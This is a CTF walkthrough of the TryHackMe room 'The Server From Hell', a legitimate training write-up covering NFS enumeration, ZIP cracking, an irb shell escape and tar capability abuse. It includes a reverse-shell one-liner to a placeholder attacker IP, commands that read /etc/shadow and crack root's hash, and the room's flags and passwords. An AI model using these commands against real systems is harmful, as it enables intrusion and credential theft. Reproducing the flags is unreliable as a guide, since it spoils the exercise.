---
tags:
  - CTF
  - TryHackMe
  - writeup
  - capabilities
  - firewall
  - linux
  - nfs
  - privesc
  - ruby
  - shell-escape
  - tar
  - zip-cracking
  - firewall-evasion
  - ruby-shell-escape
  - linux-capabilities
difficulty: Medium
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
---

# The Server From Hell — TryHackMe

## Room Info
- **Platform:** TryHackMe
- **Difficulty:** Medium
- **Category:** Firewall Evasion / NFS / ZIP Cracking / Ruby Shell Escape / Linux Capabilities
- **Link:** https://tryhackme.com/r/room/theserverfromhell
- **Creator:** DeadPackets

---

## Summary

A box with a deceptive firewall that reports every port as open, making standard nmap scans useless. Starting at port 1337 (as instructed), you're told to scan banners on ports 1-100. A banner on port 21 points to port 12345, which reveals a misconfigured NFS share. Mounting the share yields a password-protected `backup.zip`. Cracking the ZIP extracts hades's SSH private key, a flag, and a hint about the SSH port range. SSH on port 3333 drops into an Interactive Ruby (irb) shell instead of bash. Escaping the restricted shell via `system("/bin/bash")` yields user access. Root escalation abuses `/bin/tar` with `cap_dac_read_search` capability, allowing reading of any file on the system (including `/etc/shadow` for hash cracking or directly reading root.txt via tar).

---

## Flags

| Question | Answer |
|----------|--------|
| flag.txt (from ZIP) | `thm{h0p3_y0u_l1k3d_th3_f1r3w4ll}` |
| user.txt | `thm{sh3ll_3c4p3_15_v3ry_1337}` |
| root.txt | `thm{w0w_n1c3_3sc4l4t10n}` |

---

## Enumeration

### The Firewall Trick

Standard nmap scans show **every port as open**. The firewall is configured to respond to SYN probes on all ports, making traditional port scanning unreliable. The room instructs you to start at port 1337.

> [!warning] Nmap is Useless Here
> The deception firewall responds to every SYN probe, so a full port scan shows 65535 open ports. Don't waste time trying to filter real services from fake ones -- follow the breadcrumbs starting at port 1337.

### Port 1337 -- Starting Point

```bash
nc <TARGET_IP> 1337
```

```
Welcome traveller, to the beginning of your journey
To begin, find the trollface
Legend says he's hiding in the first 100 ports
Try printing the banners from the ports
```

### Banner Grabbing Ports 1-100

```bash
for i in {1..100}; do echo "" | nc -w1 <TARGET_IP> $i 2>/dev/null; done
```

Or use nmap with banner scripts:

```bash
nmap <TARGET_IP> -p 1-100 -T4 --script=banner
```

Among the banners, port 21 contains a message pointing to port 12345. Most other banners just show the number `12345` repeatedly.

### Port 12345 -- NFS Hint

```bash
nc <TARGET_IP> 12345
```

```
NFS shares are cool, especially when they are misconfigured
It's on the standard port, no need for another scan
```

### NFS Enumeration

```bash
showmount -e <TARGET_IP>
```

```
Export list for <TARGET_IP>:
/home/nfs *
```

The `/home/nfs` share is exported to everyone (`*`).

---

## Exploitation -- NFS → ZIP → SSH Key

### Mount the NFS Share

```bash
mkdir /tmp/nfs_mount
sudo mount -t nfs <TARGET_IP>:/home/nfs /tmp/nfs_mount
ls /tmp/nfs_mount
# backup.zip
cp /tmp/nfs_mount/backup.zip .
```

### Crack the ZIP Password

```bash
zip2john backup.zip > zip_hash.txt
john zip_hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
# Password: zxcvbnm
```

### Extract Contents

```bash
unzip backup.zip
# Password: zxcvbnm
```

```
home/hades/.ssh/id_rsa          — SSH private key
home/hades/.ssh/id_rsa.pub      — SSH public key
home/hades/.ssh/authorized_keys — authorized keys
home/hades/.ssh/hint.txt        — hint about SSH port
home/hades/.ssh/flag.txt        — first flag
```

**flag.txt:** `thm{h0p3_y0u_l1k3d_th3_f1r3w4ll}`

**hint.txt** suggests SSH is running on a port between certain numbers. Scanning the suggested range (or trying common non-standard ports) reveals SSH on port **3333**.

```bash
nmap <TARGET_IP> -p 2000-4000 --script=banner
# Port 3333: OpenSSH
```

---

## SSH -- Ruby Shell Escape

### Connecting

```bash
chmod 600 home/hades/.ssh/id_rsa
ssh -i home/hades/.ssh/id_rsa hades@<TARGET_IP> -p 3333
```

Instead of a bash prompt, you're dropped into an **Interactive Ruby (irb)** shell:

```
Welcome to hell. We hope you enjoy your stay!
irb(main):001:0>
```

### Escaping the Restricted Shell

The `system()` function in Ruby executes shell commands:

```ruby
irb(main):001:0> system("/bin/bash")
```

Or spawn a reverse shell for a more stable connection:

```ruby
irb(main):001:0> system("bash -c 'bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1'")
```

> [!tip] Alternative: Direct Command via SSH
> You can bypass the irb shell entirely from the SSH command line:
> `ssh -i id_rsa hades@<TARGET_IP> -p 3333 -t "system('/bin/bash')"`
> Or use the `-t` flag with a bash command directly.

### User Flag

```bash
cat /home/hades/user.txt
# thm{sh3ll_3c4p3_15_v3ry_1337}
```

---

## Privilege Escalation -- Linux Capabilities (tar)

### Enumeration Dead Ends

```bash
sudo -l
# hades cannot run sudo (password unknown)

find / -perm -u=s 2>/dev/null
# No exploitable SUID binaries
```

### Capabilities Discovery

```bash
getcap -r / 2>/dev/null
```

```
/bin/tar = cap_dac_read_search+ep
```

`cap_dac_read_search` allows the binary to **bypass file read permission checks**. This means tar can read any file on the system, regardless of ownership or permissions.

### Reading root.txt Directly

```bash
tar xf /root/root.txt -I '/bin/sh -c "cat 1>&2"'
# thm{w0w_n1c3_3sc4l4t10n}
```

> [!note] How This Works
> The `-I` flag specifies a filter program. By using `/bin/sh -c "cat 1>&2"`, tar passes the file contents through cat, which outputs to stderr (displayed on screen). This effectively lets you read any file through tar's elevated capabilities.

### Alternative: Crack Root Password via /etc/shadow

```bash
cd /tmp
tar cf shadow.tar /etc/shadow
tar xf shadow.tar
cat etc/shadow
```

Extract root's hash and crack with hashcat:

```bash
hashcat -m 1800 root_hash /usr/share/wordlists/rockyou.txt
# root password: trustno1
```

Then:

```bash
su root
# Password: trustno1
```

---

## Dead Ends

| Approach | Why It Failed |
|----------|---------------|
| Standard nmap full scan | Firewall makes every port appear open |
| Connecting to random high ports | Most just return "12345" or noise |
| SSH on default port 22 | SSH is on port 3333, not 22 |
| `exit` in irb shell | Disconnects SSH session, doesn't give bash |
| SUID binaries | Nothing exploitable |
| Sudo enumeration | Password unknown for hades |
| NFS share as read-only mount | backup.zip can be copied to local machine for extraction |

---

## Bad Habits This Room Catches

> [!danger] **`getcap -r / 2>/dev/null` — Always Enumerate Linux Capabilities**
> The entire privesc is `tar` with `cap_dac_read_search`. Sudo fails, SUID finds nothing, cron is clean — if you stop there, you're stuck. Capabilities are a parallel privilege system that most beginners never check. `getcap -r /` is one command that takes seconds and catches Python/Perl/Ruby with `cap_setuid`, tar with `cap_dac_read_search`, and other binaries with elevated permissions that don't show up in any other enumeration.

> [!danger] **`ls -la` Inside FTP — Check for Hidden Directories**
> The FTP `pub` directory contains a hidden directory `.jokesonyou/` with `hellon3rd.txt`. A bare `ls` in FTP won't show it. Many beginners connect to FTP, grab the visible files, and disconnect. Always use `ls -la` (or `dir -a`) in FTP sessions. Hidden directories are a standard CTF technique and appear in real-world pentests too.

> [!danger] **Banner Grabbing on Port Ranges When Nmap Is Unreliable**
> When the firewall makes every port appear open, nmap service detection (`-sV`) produces garbage. The fix is targeted banner grabbing with `nc` or nmap's `--script=banner` on specific ranges. The message at port 1337 tells you to check ports 1-100, and port 21's banner points to port 12345. If you don't know how to banner-grab outside of nmap, you're stuck.

---

## Don't Walk Into This

> [!warning] **Typing `exit` in the Ruby irb Shell**
> When SSH drops you into an Interactive Ruby shell, the instinct is to type `exit` to "get out." But `exit` terminates the irb process, which terminates the SSH connection. You're not escaping — you're disconnecting. The correct escape is `system("/bin/bash")`, which spawns a child bash process inside the irb session. Know your restricted shell escapes: irb uses `system()`, Python uses `import pty; pty.spawn()`, Lua uses `os.execute()`.

> [!warning] **Trusting Nmap Results on a Deception Firewall**
> A full port scan shows 65,535 open ports. The instinct is to try filtering (version detection, script scans) to find "real" services. But the firewall responds to all probes equally — you'll never separate signal from noise this way. When nmap shows an impossible number of open ports, stop scanning and start reading. The room's instructions and in-band hints are the only reliable enumeration path.

> [!warning] **Running a Kernel Exploit Before Checking Capabilities**
> Ubuntu with an old kernel screams "kernel exploit." The instinct is to compile and run DirtyCow or similar. But kernel exploits are noisy, unreliable, and can crash the box (losing your shell). On this box, `tar` with `cap_dac_read_search` gives you clean, silent root-level file reads. Exhaust sudo → SUID → cron → capabilities → group memberships before reaching for kernel exploits.

---

## Key Lessons

> [!tip] Firewall Deception
> When every port shows as open, the firewall is configured to respond to probes indiscriminately. This is a real-world technique called a "tarpit" or deception firewall. Don't trust nmap results blindly. Fall back to targeted enumeration: connect to known ports, grab banners, and follow the hints.

> [!tip] Banner Grabbing at Scale
> When told to check banners on a range of ports, use a simple bash loop:
> `for i in {1..100}; do echo "" | nc -w1 <TARGET_IP> $i 2>/dev/null; done`
> Or nmap's `--script=banner` for cleaner output. Look for strings that differ from the pattern.

> [!tip] NFS Misconfiguration
> An NFS share exported to `*` (everyone) is a classic misconfiguration. Always check `showmount -e` when NFS is present. The share may contain backups, SSH keys, or config files.

> [!tip] Ruby irb Shell Escape
> When dropped into an irb (Interactive Ruby) shell, use `system("/bin/bash")` or `exec("/bin/bash")` to spawn a proper shell. This is analogous to Python's `import os; os.system("/bin/bash")` or `import pty; pty.spawn("/bin/bash")`. GTFOBins documents shell escapes for many restricted environments.

> [!tip] cap_dac_read_search on tar
> The `cap_dac_read_search` capability allows a binary to bypass file permission checks for reading. When tar has this capability, it can archive and extract any file on the system, including `/etc/shadow`, SSH keys, and flags in `/root/`. The `-I` flag trick (`tar xf file -I '/bin/sh -c "cat 1>&2"'`) is a clean one-liner for reading files.

> [!tip] ZIP Password Cracking
> `zip2john` + John the Ripper is the standard approach for password-protected ZIPs. `fcrackzip` is an alternative. Both work well with rockyou.

---


---

## Lessons Learned

**Rabbit holes are part of the process** — documenting what didn't work is as valuable as what did.

**Privilege escalation** — always enumerate SUID binaries, sudo permissions, and cron jobs systematically.

**SSH key hygiene** — private keys with weak permissions or left in accessible locations enable lateral movement.

## Tools Used

- `nmap` (banner scripts)
- `nc` / `netcat` (banner grabbing, port probing)
- `showmount` (NFS enumeration)
- `mount` (NFS share mounting)
- `zip2john` + `john` (ZIP cracking)
- `ssh` (with non-standard port)
- `getcap` (capability enumeration)
- `tar` (capability exploitation)
- `hashcat` (optional, /etc/shadow cracking)

---

## Tags

#ctf #thm #tryhackme #firewall #nfs #zip-cracking #ruby #shell-escape #capabilities #tar #privesc #linux

---

*TryHackMe — The Server From Hell | Pwned*
